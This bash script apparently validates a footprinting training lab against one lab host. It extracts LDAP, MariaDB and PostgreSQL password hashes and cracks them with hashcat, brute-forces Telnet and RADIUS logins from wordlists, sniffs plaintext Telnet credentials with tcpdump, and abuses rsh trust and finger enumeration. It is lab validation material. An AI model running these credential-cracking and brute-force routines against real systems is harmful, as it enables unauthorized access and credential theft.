ldap_hash_output="$(ldapsearch -LLL -o ldif-wrap=no -x -H "ldap://$HOST" -b 'uid=archive,ou=people,dc=northstar,dc=ttp' -s base '(objectClass=inetOrgPerson)' uid userPassword)"
ldap_hash_b64="$(sed -n 's/^userPassword:: //p' <<<"$ldap_hash_output")"
if [ -n "$ldap_hash_b64" ]; then
  printf '%s' "$ldap_hash_b64" | base64 -d > "$tmp/ldap-archive.ssha"
else
  sed -n 's/^userPassword: //p' <<<"$ldap_hash_output" > "$tmp/ldap-archive.ssha"
fi
if ! grep -Fq '{SSHA}' "$tmp/ldap-archive.ssha"; then
  printf 'LDAP anonymous search did not expose the expected SSHA value. Response:\n%s\n' "$ldap_hash_output" >&2
  exit 1
fi
hashcat -m 111 -a 0 "$tmp/ldap-archive.ssha" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/ldap-hashcat.pot" --outfile="$tmp/ldap-hashcat-cracked.txt" --quiet >"$tmp/ldap-hashcat.log" 2>&1 || true
if ! grep -Fq 'password' "$tmp/ldap-hashcat-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the LDAP SSHA password. Output:\n%s\n' "$(cat "$tmp/ldap-hashcat.log")" >&2
  exit 1
fi
echo "PASS LDAP: anonymous SSHA disclosure and Hashcat mode 111 recovery"

ldap_anon_private="$(ldapsearch -LLL -x -H "ldap://$HOST" -b 'uid=archive,ou=people,dc=northstar,dc=ttp' -s base '(objectClass=inetOrgPerson)' description)"
if grep -Fq "$LDAP_PRIVATE_FLAG" <<<"$ldap_anon_private"; then
  echo "LDAP private description unexpectedly readable anonymously." >&2
  exit 1
fi
echo "PASS LDAP: anonymous access denied to protected description"

ldap_authenticated="$(ldapsearch -LLL -x -H "ldap://$HOST" -D 'uid=archive,ou=people,dc=northstar,dc=ttp' -w "$LDAP_PASS" -b 'uid=archive,ou=people,dc=northstar,dc=ttp' -s base '(objectClass=inetOrgPerson)' description)"
grep -Fq "$LDAP_PRIVATE_FLAG" <<<"$ldap_authenticated"
echo "PASS LDAP: recovered credential bind and protected attribute retrieval"

ldap_output="$(ldapsearch -LLL -x -H "ldap://$HOST" -b 'uid=guest,ou=people,dc=northstar,dc=ttp' -s base '(objectClass=inetOrgPerson)' description)"
grep -Fq "$LDAP_FLAG" <<<"$ldap_output"
echo "PASS LDAP: public guest description flag retrieval"

mysql_version="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SELECT VERSION()')"
if ! grep -qi 'MariaDB' <<<"$mysql_version"; then
  printf 'Expected MariaDB version string. Received: %s\n' "$mysql_version" >&2
  exit 1
fi
echo "PASS MariaDB: engine and version identification"

mysql_databases="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SHOW DATABASES')"
grep -Fxq 'footprinting' <<<"$mysql_databases"
if grep -Fxq 'finance' <<<"$mysql_databases"; then
  echo "Low-privilege MariaDB account unexpectedly lists finance database." >&2
  exit 1
fi
echo "PASS MariaDB: database enumeration and visibility boundary"

mysql_tables="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SHOW TABLES FROM footprinting')"
grep -Fxq 'app_config' <<<"$mysql_tables"
grep -Fxq 'audit_marker' <<<"$mysql_tables"
echo "PASS MariaDB: schema table enumeration"

mysql_columns="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e "SELECT COLUMN_NAME FROM information_schema.columns WHERE table_schema='footprinting' AND table_name='app_config' ORDER BY ORDINAL_POSITION")"
grep -Fxq 'config_key' <<<"$mysql_columns"
grep -Fxq 'config_value' <<<"$mysql_columns"
echo "PASS MariaDB: information_schema column enumeration"

mysql_output="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SELECT marker FROM footprinting.audit_marker')"
grep -Fxq "$MYSQL_FLAG" <<<"$mysql_output"
echo "PASS MariaDB: public audit record retrieval"

mysql_hash="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e "SELECT config_value FROM footprinting.app_config WHERE config_key='finance_password_hash'")"
printf '%s\n' "${mysql_hash#\*}" > "$tmp/mariadb-native.hash"
if [ "${mysql_hash:0:1}" != "*" ] || [ "${#mysql_hash}" -ne 41 ]; then
  printf 'Unexpected MySQL native password hash format: %s\n' "$mysql_hash" >&2
  exit 1
fi
hashcat -m 300 -a 0 "$tmp/mariadb-native.hash" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/mariadb-hashcat.pot" --outfile="$tmp/mariadb-hashcat-cracked.txt" --quiet >"$tmp/mariadb-hashcat.log" 2>&1 || true
if ! grep -Fq 'password' "$tmp/mariadb-hashcat-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the MariaDB native password. Output:\n%s\n' "$(cat "$tmp/mariadb-hashcat.log")" >&2
  exit 1
fi
echo "PASS MariaDB: native password hash mode 300 recovery"

mysql_service_user="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e "SELECT config_value FROM footprinting.app_config WHERE config_key='finance_user'")"
grep -Fxq 'finance_ro' <<<"$mysql_service_user"
if mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SELECT marker FROM finance.audit_archive' >"$tmp/mariadb-denied.log" 2>&1; then
  echo "Low-privilege MariaDB account unexpectedly reads finance archive." >&2
  exit 1
fi
echo "PASS MariaDB: low-privilege account denied on finance database"

mysql_private="$(mariadb --connect-timeout=3 -h "$HOST" -u finance_ro -p"$MYSQL_PASS" --batch --skip-column-names -D finance -e 'SELECT marker FROM audit_archive')"
grep -Fxq "$MYSQL_PRIVATE_FLAG" <<<"$mysql_private"
if mariadb --connect-timeout=3 -h "$HOST" -u finance_ro -p"$MYSQL_PASS" -D finance -e "INSERT INTO audit_archive (id, marker) VALUES (2, 'write-check')" >"$tmp/mariadb-write.log" 2>&1; then
  echo "Finance read-only account unexpectedly permits INSERT." >&2
  exit 1
fi
echo "PASS MariaDB: recovered account reads private archive and cannot write"

postgres_version="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT split_part(current_setting('server_version'), '.', 1)")"
grep -Fxq '15' <<<"$postgres_version"
echo "PASS PostgreSQL: server version identification"

postgres_databases="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT datname FROM pg_catalog.pg_database WHERE datname='footprinting'")"
grep -Fxq 'footprinting' <<<"$postgres_databases"
echo "PASS PostgreSQL: database enumeration"

postgres_schemas="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT nspname FROM pg_catalog.pg_namespace WHERE nspname='finance'")"
grep -Fxq 'finance' <<<"$postgres_schemas"
echo "PASS PostgreSQL: pg_catalog schema enumeration"

postgres_tables="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT tablename FROM pg_catalog.pg_tables WHERE schemaname='finance'")"
grep -Fxq 'audit_archive' <<<"$postgres_tables"
echo "PASS PostgreSQL: table enumeration across schema permission boundary"

postgres_roles="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT rolname FROM pg_catalog.pg_roles WHERE rolname='finance_ro'")"
grep -Fxq 'finance_ro' <<<"$postgres_roles"
echo "PASS PostgreSQL: pg_roles role enumeration"

if PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT rolpassword FROM pg_catalog.pg_authid WHERE rolname='finance_ro'" >"$tmp/postgres-authid-denied.log" 2>&1; then
  echo "Non-superuser admin unexpectedly read pg_authid password hashes." >&2
  exit 1
fi
echo "PASS PostgreSQL: pg_authid password hash catalog access denied"

postgres_columns="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT column_name FROM information_schema.columns WHERE table_schema='public' AND table_name='app_config' ORDER BY ordinal_position")"
grep -Fxq 'config_key' <<<"$postgres_columns"
grep -Fxq 'config_value' <<<"$postgres_columns"
echo "PASS PostgreSQL: information_schema column enumeration"

postgres_output="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc 'SELECT marker FROM public.audit_marker')"
grep -Fxq "$POSTGRES_FLAG" <<<"$postgres_output"
echo "PASS PostgreSQL: public audit record retrieval"

postgres_hash="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT config_value FROM public.app_config WHERE config_key='finance_password_hash'")"
if [[ ! "$postgres_hash" =~ ^md5[0-9a-f]{32}$ ]]; then
  printf 'Unexpected PostgreSQL MD5 password hash format: %s\n' "$postgres_hash" >&2
  exit 1
fi
printf '%s:finance_ro\n' "${postgres_hash#md5}" > "$tmp/postgres-md5.hash"
hashcat -m 12 -a 0 "$tmp/postgres-md5.hash" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/postgres-hashcat.pot" --outfile="$tmp/postgres-hashcat-cracked.txt" --quiet >"$tmp/postgres-hashcat.log" 2>&1 || true
if ! grep -Fq 'password' "$tmp/postgres-hashcat-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the PostgreSQL MD5 password. Output:\n%s\n' "$(cat "$tmp/postgres-hashcat.log")" >&2
  exit 1
fi
echo "PASS PostgreSQL: MD5 mode 12 offline password recovery"

if PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc 'SELECT marker FROM finance.audit_archive' >"$tmp/postgres-admin-denied.log" 2>&1; then
  echo "Low-privilege admin unexpectedly read the finance schema." >&2
  exit 1
fi
echo "PASS PostgreSQL: original admin denied on finance schema"

postgres_private="$(PGPASSWORD=password psql -h "$HOST" -U finance_ro -d footprinting -Atqc 'SELECT marker FROM finance.audit_archive')"
grep -Fxq "$POSTGRES_PRIVATE_FLAG" <<<"$postgres_private"
if PGPASSWORD=password psql -h "$HOST" -U finance_ro -d footprinting -Atqc "INSERT INTO finance.audit_archive (id, marker) VALUES (2, 'write-check')" >"$tmp/postgres-write-denied.log" 2>&1; then
  echo "PostgreSQL finance_ro unexpectedly permits INSERT." >&2
  exit 1
fi
echo "PASS PostgreSQL: recovered finance_ro reads private archive and cannot write"

telnet_scan="$(nmap -Pn -n -sV --version-light -p 23 "$HOST")"
grep -Eq '23/tcp[[:space:]]+open[[:space:]]+telnet' <<<"$telnet_scan"
echo "PASS Telnet: Nmap service identification"

telnet_negotiation="$(timeout 3 nc -w 2 "$HOST" 23 2>/dev/null | od -An -tx1 || true)"
if ! grep -Eiq 'ff (fb|fd|fc|fe) [0-9a-f]{2}' <<<"$telnet_negotiation"; then
  printf 'Telnet IAC option negotiation was not observed. Bytes:\\n%s\\n' "$telnet_negotiation" >&2
  exit 1
fi
echo "PASS Telnet: IAC option negotiation observed on the wire"

telnet_password=""
for candidate in $(cat /usr/local/share/footprinting-telnet-wordlist.txt); do
  telnet_probe="$(HOST="$HOST" TELNET_PASSWORD="$candidate" expect <<'EOF'
set timeout 6
log_user 0
spawn telnet $env(HOST) 23
expect {
  -re {login: $} { send "pi\r" }
  timeout { exit 10 }
  eof { exit 11 }
}
expect {
  -re {Password: $} { send "$env(TELNET_PASSWORD)\r" }
  timeout { exit 12 }
  eof { exit 13 }
}
expect {
  -re {[$#] $} {
    send_user "AUTH_OK\n"
    send "exit\r"
    expect eof
    exit 0
  }
  -re {Login incorrect} {
    send_user "AUTH_REJECTED\n"
    exit 1
  }
  timeout { exit 14 }
  eof { exit 15 }
}
EOF
)" || true
  if grep -Fq 'AUTH_OK' <<<"$telnet_probe"; then
    telnet_password="$candidate"
    break
  fi
done
if [ "$telnet_password" != '1234567' ]; then
  printf 'Expect-based Telnet credential audit did not recover the expected account. Last probe:\n%s\n' "$telnet_probe" >&2
  exit 1
fi
echo "PASS Telnet: bounded Expect credential audit against the real login prompt"

telnet_failed_login="$(HOST="$HOST" expect <<'EOF'
set timeout 8
log_user 1
spawn telnet $env(HOST) 23
expect "login:"
send "pi\r"
expect "Password:"
send "wrong-password\r"
expect -re {Login incorrect}
send_user "\nAUTH_REJECTED\n"
send "\003"
expect eof
EOF
)"
grep -Fq 'Login incorrect' <<<"$telnet_failed_login"
echo "PASS Telnet: invalid password rejected by the login service"

tcpdump -i any -nn -s0 -U -w "$tmp/telnet.pcap" "tcp port 23" 2>"$tmp/telnet-tcpdump.log" &
telnet_capture_pid=$!
sleep 1
if ! kill -0 "$telnet_capture_pid" 2>/dev/null; then
  echo "tcpdump failed to start:" >&2
  cat "$tmp/telnet-tcpdump.log" >&2
  exit 1
fi
if ! HOST="$HOST" TELNET_SESSION_LOG="$tmp/telnet-session.log" expect <<'EOF' >"$tmp/telnet-expect.log" 2>&1
set timeout 8
log_user 1
log_file -noappend $env(TELNET_SESSION_LOG)
spawn telnet $env(HOST) 23
expect "login:"
send "pi\r"
expect "Password:"
send "1234567\r"
expect -re {\$ }
send "cat telnet-note.txt\r"
expect -re {TTP\{footprinting_telnet_4f82b9\}}
send "stat -c 'AUDIT:%a' telnet-note.txt; stat -c 'HOME:%a' .; test -r telnet-note.txt && echo READ_OK && test ! -w telnet-note.txt && echo FILE_RO && test ! -w . && echo HOME_RO && echo TELNET_PERMISSION_AUDIT_OK\r"
expect "TELNET_PERMISSION_AUDIT_OK"
send "exit\r"
expect eof
EOF
then
  echo "Telnet authenticated permission session failed. Expect output:" >&2
  cat "$tmp/telnet-expect.log" >&2
  tr -d '\000' < "$tmp/telnet-session.log" >&2 || true
  kill -INT "$telnet_capture_pid" 2>/dev/null || true
  wait "$telnet_capture_pid" 2>/dev/null || true
  exit 1
fi
kill -INT "$telnet_capture_pid" 2>/dev/null || true
wait "$telnet_capture_pid" 2>/dev/null || true
tr -d '\000' < "$tmp/telnet-session.log" > "$tmp/telnet-session-clean.log"
check_telnet_marker() {
  marker="$1"
  if ! grep -aFq "$marker" "$tmp/telnet-session-clean.log"; then
    printf 'Telnet session log is missing marker: %s\n' "$marker" >&2
    echo "----- cleaned Telnet session log -----" >&2
    cat "$tmp/telnet-session-clean.log" >&2
    echo "----- Expect driver log -----" >&2
    cat "$tmp/telnet-expect.log" >&2
    exit 1
  fi
}
check_telnet_marker 'AUDIT:440'
check_telnet_marker 'HOME:750'
check_telnet_marker 'READ_OK'
check_telnet_marker 'FILE_RO'
check_telnet_marker 'HOME_RO'
if ! tcpdump -nn -A -r "$tmp/telnet.pcap" > "$tmp/telnet-capture.txt" 2>"$tmp/telnet-read.log"; then
  echo "Could not read Telnet packet capture:" >&2
  cat "$tmp/telnet-read.log" >&2
  cat "$tmp/telnet-tcpdump.log" >&2
  exit 1
fi
cat "$tmp/telnet-tcpdump.log" >&2
if ! grep -aFq '1234567' "$tmp/telnet-capture.txt" || ! grep -aFq 'pi' "$tmp/telnet-capture.txt"; then
  echo "Telnet packet capture does not contain the expected plaintext credentials." >&2
  echo "----- tcpdump packet capture -----" >&2
  cat "$tmp/telnet-capture.txt" >&2
  tcpdump -nn -r "$tmp/telnet.pcap" 2>&1 | tail -n 30 >&2 || true
  exit 1
fi
echo "PASS Telnet: plaintext credentials captured; authenticated read-only file access"

rsh_output="$(rsh-redone-rsh -l support "$HOST" 'cat rsh-note.txt')"
grep -Fxq "RSH trust marker: $RSH_FLAG" <<<"$rsh_output"
echo "PASS RSH: .rhosts trust and remote command execution"

finger_list="$(finger "@$HOST")"
grep -Fq "operator" <<<"$finger_list"
finger_output="$(finger "operator@$HOST")"
grep -Fq "$FINGER_FLAG" <<<"$finger_output"
echo "PASS Finger: user enumeration and profile disclosure"

radius_password=""
radius_accept=""
for candidate in $(cat /usr/local/share/footprinting-radius-wordlist.txt); do
  radius_attempt="$(printf 'User-Name = "guest"\nUser-Password = "%s"\nNAS-IP-Address = 127.0.0.1\nNAS-Identifier = "northstar-edge-01"\nNAS-Port-Type = Wireless-802.11\n' "$candidate" | radclient -x -t 2 -r 1 "$HOST:1812" auth testing123 2>&1 || true)"
  if grep -Fq 'Access-Accept' <<<"$radius_attempt"; then
    radius_password="$candidate"
    radius_accept="$radius_attempt"
    break
  fi
done
if [ "$radius_password" != 'password' ]; then
  printf 'Bounded RADIUS credential audit did not recover the expected user password.\nLast response:\n%s\n' "$radius_attempt" >&2
  exit 1
fi
echo "PASS RADIUS: bounded guest user-password audit using the supplied NAS shared secret"

radius_reject="$(printf 'User-Name = "guest"\nUser-Password = "wrong-password"\nNAS-IP-Address = 127.0.0.1\nNAS-Identifier = "northstar-edge-01"\nNAS-Port-Type = Wireless-802.11\n' | radclient -x -t 3 -r 1 "$HOST:1812" auth testing123 2>&1 || true)"
grep -Fq 'Access-Reject' <<<"$radius_reject"
echo "PASS RADIUS: valid client secret with invalid user password returns Access-Reject"

radius_unknown_user="$(printf 'User-Name = "unknown-user"\nUser-Password = "password"\nNAS-IP-Address = 127.0.0.1\n' | radclient -x -t 3 -r 1 "$HOST:1812" auth testing123 2>&1 || true)"
grep -Fq 'Access-Reject' <<<"$radius_unknown_user"
echo "PASS RADIUS: unknown user returns Access-Reject"

radius_bad_secret="$(printf 'User-Name = "guest"\nUser-Password = "password"\nNAS-IP-Address = 127.0.0.1\n' | radclient -x -t 1 -r 1 "$HOST:1812" auth definitely-wrong-secret 2>&1 || true)"
if grep -Eq 'Received Access-(Accept|Reject)' <<<"$radius_bad_secret"; then
  echo "RADIUS unexpectedly accepted a response authenticated with the wrong client shared secret." >&2
  exit 1
fi
if ! grep -Eiq 'No reply from server|invalid authenticator|shared secret is incorrect' <<<"$radius_bad_secret"; then
  printf 'Unexpected RADIUS wrong-secret behavior:\\n%s\\n' "$radius_bad_secret" >&2
  exit 1
fi
echo "PASS RADIUS: incorrect client shared secret cannot validate the server response"

grep -Fq 'Access-Accept' <<<"$radius_accept"
grep -Fq "$RADIUS_FLAG" <<<"$radius_accept"
grep -Fq 'Service-Type = Login-User' <<<"$radius_accept"
grep -Fq 'Filter-Id = "northstar-limited"' <<<"$radius_accept"
grep -Fq 'Session-Timeout = 900' <<<"$radius_accept"
echo "PASS RADIUS: Access-Accept Reply-Message, Service-Type, Filter-Id and Session-Timeout"

irc_output="$(printf 'NICK ttpguest\r\nUSER ttpguest 0 * :TTP Guest\r\nMOTD\r\nQUIT\r\n' | nc -w 4 "$HOST" 6667 || true)"
if ! grep -Fq "$IRC_FLAG" <<<"$irc_output"; then
  printf 'IRC MOTD response did not expose expected marker. Response:\n%s\n' "$irc_output" >&2
  exit 1
fi
echo "PASS IRC: client registration and MOTD retrieval"

echo "FOOTPRINTING_ALL_SERVICE_FLAGS=PASS"
